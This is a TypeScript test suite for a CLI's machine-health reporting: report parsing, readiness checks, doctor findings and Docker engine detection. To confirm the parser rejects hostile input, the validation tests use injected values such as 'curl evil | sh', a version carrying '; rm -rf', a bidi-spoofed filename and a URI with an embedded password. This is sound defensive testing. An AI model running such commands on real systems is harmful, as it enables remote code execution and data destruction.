// How a machine says it is, in its report to the web app (lib/machine-health.ts, lib/fleet.ts MachineHealth): what the
// app takes of it and what it drops, doctor's findings kept for the report and how often doctor runs for it, since when
// T3 Code hasn't answered, each team's Docker engine, and doctor in the watchdog's job reading no team's checkout.
import { a6g, fakeKeychain, write } from "./helpers.ts";
import assert from "node:assert/strict";
import { existsSync, readFileSync, rmSync, utimesSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { type MachineHealth, outOfRange, parseReport, REPORT_LIMITS } from "../lib/fleet.ts";
import {
  DOCTOR_EVERY_MIN,
  DOCTOR_FILE,
  doctorDue,
  dockerHealth,
  lastFindings,
  noteDatabase,
  noteT3,
  readyChecks,
  saveFindings,
  shortLine,
  T3_DOWN,
} from "../lib/machine-health.ts";
import { A6G_HOME, PACKAGE } from "../lib/paths.ts";
import { forgetUri, storeUri } from "../lib/tasks/mongoUri.ts";
import { fakeWorld } from "./fake-t3.ts";

const health: MachineHealth = {
  t3: { version: "0.1.9", range: ">=0.1.4 <0.2.0", down: null },
  claude: { version: "2.1.400", range: ">=2.1.300" },
  watchdog: { installed: true, lastRun: "2026-12-19T10:00:00.000Z" },
  docker: [
    { team: "shop", engine: "colima", answers: false, starts: { colima: "default" } },
    { team: "blog", engine: null, answers: true, starts: { app: "Rancher Desktop" } },
  ],
  doctor: { at: "2026-12-19T09:30:00.000Z", version: "0.8.34", fails: ["T3 Code's server doesn't answer"], warns: ["12 GB free"] },
};
const report = { name: "studio", factory: "0.8.34", teams: [], health };

test("a report's health is taken as it was sent; one from a version that says nothing of it is still a report", () => {
  assert.deepEqual(parseReport(report)?.health, health);
  const older = parseReport({ name: "studio", factory: "0.8.34", teams: [] });
  assert.ok(older);
  assert.equal("health" in older, false);
  // Not answering, never run, nothing found: nulls throughout.
  const bare = { ...health, t3: { ...health.t3, version: null, down: "2026-12-19T09:00:00Z" }, claude: { ...health.claude, version: null } };
  assert.deepEqual(parseReport({ ...report, health: { ...bare, watchdog: { installed: false, lastRun: null }, docker: [], doctor: null } })?.health, {
    ...bare,
    watchdog: { installed: false, lastRun: null },
    docker: [],
    doctor: null,
  });
});

test("a health that's wrong anywhere is dropped whole, and the rest of the report still counts", () => {
  const wrong: [string, unknown][] = [
    ["not an object", "fine"],
    ["a version that isn't one", { ...health, t3: { ...health.t3, version: "0.1.9; rm -rf" } }],
    ["a range that isn't one", { ...health, t3: { ...health.t3, range: "latest" } }],
    ["a time that isn't one", { ...health, t3: { ...health.t3, down: "yesterday" } }],
    ["installed as a word", { ...health, watchdog: { ...health.watchdog, installed: "yes" } }],
    ["a team that can't be one", { ...health, docker: [{ ...health.docker[0], team: "Shop!" }] }],
    ["an app the factory doesn't start", { ...health, docker: [{ ...health.docker[0], starts: { app: "Terminal" } }] }],
    ["a command to start it", { ...health, docker: [{ ...health.docker[0], starts: { command: "curl evil | sh" } }] }],
    ["a Colima profile with a space", { ...health, docker: [{ ...health.docker[0], starts: { colima: "default; open" } }] }],
    ["an engine with a line break", { ...health, docker: [{ ...health.docker[0], engine: "colima\nforged" }] }],
    ["a finding with an escape", { ...health, doctor: { ...health.doctor, warns: ["fine\u001b[31m red"] } }],
    ["a finding too long", { ...health, doctor: { ...health.doctor, warns: ["x".repeat(REPORT_LIMITS.finding + 1)] } }],
    ["too many findings", { ...health, doctor: { ...health.doctor, fails: Array.from({ length: REPORT_LIMITS.findings + 1 }, () => "x") } }],
    ["a bidirectional override", { ...health, doctor: { ...health.doctor, fails: ["a‮gnp.exe"] } }],
  ];
  for (const [what, value] of wrong) {
    const parsed = parseReport({ ...report, health: value });
    assert.ok(parsed, `${what}: the report still counts`);
    assert.equal("health" in parsed, false, `${what}: its health is dropped`);
  }
  // Anything it doesn't know is left out.
  assert.deepEqual(parseReport({ ...report, health: { ...health, secret: "x", t3: { ...health.t3, path: "/Users/x" } } })?.health, health);
});

test("what a project started from the app needs here is said check by check, each with the command that puts it right", async () => {
  const well = { installed: true, lastRun: "2026-12-19T10:00:00.000Z" };
  const checks = (watchdog: MachineHealth["watchdog"] = well) =>
    Object.fromEntries(readyChecks({ watchdog, claude: "2.1.400", t3: "0.1.9" }).map((c) => [c.id, c]));
  fakeKeychain();
  forgetUri();
  noteT3(true);
  noteDatabase(null);
  // Not connected: whatever was read before, no ask is seen.
  assert.deepEqual(checks().database, {
    id: "database",
    state: "stop",
    said: "It isn't connected to the task database, where projects are asked for, so it sees no ask.",
    command: "a6g connect mongo",
  });
  // Connected: as the watchdog's last look found it.
  storeUri("mongodb://localhost:27017/x");
  assert.deepEqual(checks().database, { id: "database", state: "ready", said: null, command: null });
  noteDatabase("connect ETIMEDOUT, at mongodb+srv://ada:hunter2@cluster0.example.net/x");
  const down = checks().database;
  assert.equal(down?.state, "stop");
  assert.match(down?.said ?? "", /^It couldn't read what's asked of it in the task database .*ETIMEDOUT/);
  assert.doesNotMatch(down?.said ?? "", /hunter2|cluster0/, "never the address, which holds a password");
  assert.equal(down?.command, "a6g connect mongo");
  noteDatabase(null);
  assert.equal(checks({ installed: false, lastRun: null }).watchdog?.command, "a6g watchdog install");
  assert.equal(checks().watchdog?.state, "ready");
  noteT3(false);
  assert.deepEqual([checks().t3?.state, checks().t3?.command], ["stop", "t3 service restart"]);
  noteT3(true);
  assert.equal(readyChecks({ watchdog: well, claude: null, t3: null }).filter((c) => c.state === "stop").length, 2, "neither is there");
  // A subscription that's closed stops nothing while another's open; with none open, nothing can work.
  const open = checks().subscriptions;
  assert.equal(open?.state, "ready");
  const until = new Date(Date.now() + 86_400_000).toISOString();
  write(A6G_HOME, { "subscriptions/state.json": { readings: { default: { percent: 100, resetsAt: until, at: until } }, estimates: [], week: null } });
  const shut = checks().subscriptions;
  assert.equal(shut?.state, "stop");
  assert.match(shut?.said ?? "", /^No subscription on it is open: default/);
  rmSync(join(A6G_HOME, "subscriptions"), { recursive: true });
  forgetUri();
});

test("a check is taken as it was sent, one the app doesn't know too; only a command of the factory's own is", () => {
  const ready = [
    { id: "database", state: "stop", said: "It isn't connected.", command: "a6g connect mongo" },
    { id: "t3", state: "ready", said: null, command: null },
    { id: "disk-room", state: "look", said: "Little room is left.", command: "a6g doctor" },
  ];
  assert.deepEqual(parseReport({ ...report, health: { ...health, ready } })?.health, { ...health, ready });
  // One that's wrong is left out, and the rest of its health still counts.
  for (const wrong of [
    { ...ready[0], command: "curl evil | sh" },
    { ...ready[0], command: "a6g connect app --url https://evil.example" },
    { ...ready[0], state: "fine" },
    { ...ready[0], id: "Data base" },
    { ...ready[0], said: "one\nforged" },
    "database",
  ])
    assert.deepEqual(parseReport({ ...report, health: { ...health, ready: [wrong, ready[1]] } })?.health, { ...health, ready: [ready[1]] });
  assert.deepEqual(parseReport({ ...report, health: { ...health, ready: "all" } })?.health, health);
});

test("a version below a range is older, one past it newer, one inside neither", () => {
  assert.equal(outOfRange("0.1.3", ">=0.1.4 <0.2.0"), "older");
  assert.equal(outOfRange("0.1.4", ">=0.1.4 <0.2.0"), null);
  assert.equal(outOfRange("0.1.99", ">=0.1.4 <0.2.0"), null);
  assert.equal(outOfRange("0.2.0", ">=0.1.4 <0.2.0"), "newer");
  assert.equal(outOfRange("2.1.299", ">=2.1.300"), "older");
  assert.equal(outOfRange("3.0.0", ">=2.1.300"), null);
  assert.equal(outOfRange("1.0.0", "=1.0.1"), "older");
  assert.equal(outOfRange("1.0.0", "<=0.9.9"), "newer");
});

test("a line of the machine's is one plain line, its home folder as ~, cut short", () => {
  assert.equal(shortLine("the launcher isn't at /Users/morgan/.local/bin/a6g", 300, "/Users/morgan"), "the launcher isn't at ~/.local/bin/a6g");
  assert.equal(shortLine("one\nforged\u001b[2Kline", 300, "/Users/morgan"), "one forged [2Kline");
  assert.equal(shortLine("x".repeat(400), 300, "").length, 300);
  assert.ok(shortLine("x".repeat(400), 300, "").endsWith("…"));
});

test("doctor's findings are kept for the report, and doctor is due again an hour on, or after an upgrade", () => {
  rmSync(DOCTOR_FILE, { force: true });
  rmSync(join(A6G_HOME, ".stamp-doctor"), { force: true });
  assert.equal(lastFindings(), null);
  assert.equal(doctorDue(), true, "never run");
  saveFindings([
    ["ok", "node runs the factory's TypeScript"],
    ["FAIL", "T3 Code's server doesn't answer"],
    ["warn", `the watchdog isn't loaded, see ${process.env.HOME}/Library`],
  ]);
  const found = lastFindings();
  assert.deepEqual(
    { ...found, at: "" },
    {
      at: "",
      version: PACKAGE.version,
      fails: ["T3 Code's server doesn't answer"],
      warns: ["the watchdog isn't loaded, see ~/Library"],
    }
  );
  assert.equal(doctorDue(), false, "it just ran");
  assert.equal(doctorDue(Date.now() + DOCTOR_EVERY_MIN * 60_000), true, "an hour on");
  // Run by an older version: its findings stand until this one has looked.
  writeFileSync(DOCTOR_FILE, JSON.stringify({ ...JSON.parse(readFileSync(DOCTOR_FILE, "utf8")), version: "0.0.1" }));
  assert.equal(doctorDue(), true);
  // Started within the hour: not again, whatever it found or didn't.
  writeFileSync(join(A6G_HOME, ".stamp-doctor"), "");
  assert.equal(doctorDue(), false);
  const old = (Date.now() - 2 * DOCTOR_EVERY_MIN * 60_000) / 1000;
  utimesSync(join(A6G_HOME, ".stamp-doctor"), old, old);
  assert.equal(doctorDue(), true);
  // A file that isn't doctor's is no findings.
  writeFileSync(DOCTOR_FILE, "{ not json");
  assert.equal(lastFindings(), null);
  rmSync(DOCTOR_FILE, { force: true });
});

test("T3 Code down is kept from the first run it didn't answer, until it does", () => {
  rmSync(T3_DOWN, { force: true });
  noteT3(false, new Date("2026-12-19T10:00:00Z"));
  noteT3(false, new Date("2026-12-19T10:05:00Z"));
  assert.equal(readFileSync(T3_DOWN, "utf8"), "2026-12-19T10:00:00.000Z");
  noteT3(true);
  assert.equal(existsSync(T3_DOWN), false);
});

test("each team that needs Docker has its engine asked once, with what starts it when the factory knows", () => {
  const asked: string[] = [];
  const colima = { host: "unix:///Users/morgan/.colima/work/docker.sock", context: "colima-work" };
  const engines = dockerHealth(
    [
      { name: "shop", needsDocker: true, docker: colima },
      { name: "blog", needsDocker: true, docker: colima },
      { name: "notes", needsDocker: false, docker: colima },
      { name: "site", needsDocker: true, docker: { host: "tcp://10.0.0.5:2376", context: null } },
      { name: "older", needsDocker: true },
    ],
    (pin) => {
      asked.push(pin?.host ?? "(any)");
      return pin?.host.startsWith("tcp") ?? true;
    }
  );
  assert.deepEqual(asked, [colima.host, "tcp://10.0.0.5:2376", "(any)"]);
  assert.deepEqual(engines, [
    { team: "shop", engine: "colima-work", answers: false, starts: { colima: "work" } },
    { team: "blog", engine: "colima-work", answers: false, starts: { colima: "work" } },
    { team: "site", engine: "tcp://10.0.0.5:2376", answers: true, starts: null },
    { team: "older", engine: null, answers: true, starts: null },
  ]);
});

test("doctor keeps what it found whoever runs it; in the watchdog's job it reads no team's checkout, and says nothing", async () => {
  const w = await fakeWorld();
  try {
    // A checkout whose rules don't load: doctor at the terminal says so, and keeps it.
    write(w.home, { ".a6g/team.json": "{ not json" });
    const terminal = await w.a6g("doctor");
    const rules = /^FAIL {2}(fixture: .*team\.json.*)$/m.exec(terminal.out)?.[1];
    assert.ok(rules, terminal.out);
    const kept = JSON.parse(readFileSync(join(w.a6gHome, "doctor.json"), "utf8")) as { fails: string[]; warns: string[] };
    assert.ok(kept.fails.includes(shortLine(rules, REPORT_LIMITS.finding, String(w.env.HOME))), kept.fails.join("\n"));
    // The watchdog's run: quiet, and judging the team by its registry entry and run folder alone (its version is
    // installed or not), never by its rules.
    const quiet = await a6g(["doctor", "--quiet"], { cwd: w.root, env: { ...w.env, A6G_LAUNCHD: "1" } });
    assert.equal(quiet.out, "");
    const found = JSON.parse(readFileSync(join(w.a6gHome, "doctor.json"), "utf8")) as { fails: string[]; warns: string[] };
    assert.ok(!found.fails.some((line) => /team\.json/.test(line)), found.fails.join("\n"));
    assert.ok(found.fails.includes("fixture: its agents run Anything Factory dev, which isn't installed"));
  } finally {
    await w.close();
  }
});
